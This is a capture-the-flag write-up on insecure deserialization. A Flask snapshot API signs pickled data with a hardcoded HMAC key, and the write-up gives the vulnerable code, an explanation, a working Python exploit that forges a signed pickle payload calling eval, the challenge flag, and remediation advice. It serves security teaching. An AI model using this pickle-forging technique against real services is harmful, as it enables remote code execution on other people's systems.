# Challenge 3 — Trust The Process

**Category:** Insecure Deserialization
**Flag:** `CTF_CR3{H4RDC0DED_S3CRET_K1LLS_HMAC_TRUST}`

## Target

```
POST /api/c3/save-snapshot     {"state": {"file": "app.py", "line": 42}}
POST /api/c3/restore-snapshot  {"snapshot": "<base64>"}
```

```python
_SNAP_SECRET = hashlib.md5(b"codereviewer_v1").hexdigest()   # hardcoded constant

class ReviewSnapshot:
    @staticmethod
    def save(state: dict) -> str:
        payload = pickle.dumps(state)
        sig = hmac.new(_SNAP_SECRET.encode(), payload, hashlib.sha256).hexdigest()
        return base64.b64encode((sig + ":" + base64.b64encode(payload).decode()).encode()).decode()

    @staticmethod
    def restore(snapshot_b64: str):
        blob = base64.b64decode(snapshot_b64).decode()
        sig, payload_b64 = blob.split(":", 1)
        payload = base64.b64decode(payload_b64)
        expected = hmac.new(_SNAP_SECRET.encode(), payload, hashlib.sha256).hexdigest()
        if not hmac.compare_digest(sig, expected):
            raise ValueError("Signature mismatch — snapshot rejected")
        return pickle.loads(payload)        # <-- RCE if secret is known
```

## 1. The vulnerability

Two chained flaws:

1. **Predictable/hardcoded signing key.** `_SNAP_SECRET` is
   `md5(b"codereviewer_v1")` — a literal byte string sitting directly in
   the source file. It isn't randomly generated, isn't pulled from an
   environment variable or secrets store, and is identical for everyone who
   can read this file.
2. **Unsafe deserialization.** `pickle.loads()` is called on the payload
   after signature verification. Python's pickle protocol lets a crafted
   object's `__reduce__` method specify "call this function with these
   arguments" as part of reconstruction — so deserializing attacker-chosen
   bytes can execute attacker-chosen code, independent of whether those
   bytes were "validly" signed.

## 2. Why the code fails

The team's claim — *"every snapshot is HMAC-SHA256 signed, tampering is
impossible"* — conflates **integrity** with **trustworthiness of origin**.
HMAC verification proves one thing only: *whoever produced this signature
knew the key.* It says nothing about whether that signer is benign, and it
says nothing about whether the deserialized content is safe to execute —
especially once the key itself isn't actually secret.

Because `_SNAP_SECRET` is derivable from source (which any code reviewer,
or anyone with repo/read access, can see), an attacker can compute the
exact same key and sign their own pickle payload. The signature check then
passes — "Signature verified ✓" — and the code proceeds to
`pickle.loads()` on attacker-controlled bytes, at which point the second
flaw (deserialization ⇒ code execution) fires regardless of how clean the
signature looked.

The deeper lesson: a signature only ever proves what its key represents.
If the key isn't actually a secret, the signature isn't actually proof of
anything.

## 3. Impact

Remote code execution in the Flask process, despite a passing signature
check. Demonstrated here by exfiltrating an in-memory constant (`FLAG_3`),
but the same primitive generalizes to arbitrary command execution,
filesystem access, or further pivoting.

## 4. Exploit

```python
import pickle, hmac, hashlib, base64, requests

SECRET = hashlib.md5(b"codereviewer_v1").hexdigest()   # recovered from source

class Exploit:
    def __reduce__(self):
        # pickle.loads() calls eval(expr) and returns the result —
        # which the API echoes straight back to us.
        expr = "__import__('sys').modules['__main__'].FLAG_3"
        return (eval, (expr,))

payload = pickle.dumps(Exploit())
sig = hmac.new(SECRET.encode(), payload, hashlib.sha256).hexdigest()
blob = sig + ":" + base64.b64encode(payload).decode()
snapshot = base64.b64encode(blob.encode()).decode()

r = requests.post("http://localhost:5001/api/c3/restore-snapshot",
                   json={"snapshot": snapshot})
print(r.json())   # {'data': 'CTF_CR3{...}', 'status': 'restored'}
```

Full script: [`../exploits/c3_exploit.py`](../exploits/c3_exploit.py)

## 5. Remediation

- **Never `pickle.loads()` data that crosses a trust boundary** — network
  input, user-supplied snapshots — signed or not. Use a serialization
  format that cannot encode executable behavior (JSON, msgpack, protobuf
  with a fixed schema).
- If rich Python objects genuinely need to round-trip, use an explicit
  allow-listed constructor/schema rather than generic deserialization.
- Secrets must come from a real server-only source — a securely generated
  random value held in an environment variable or secrets manager, never
  derived from a literal constant checked into source control.
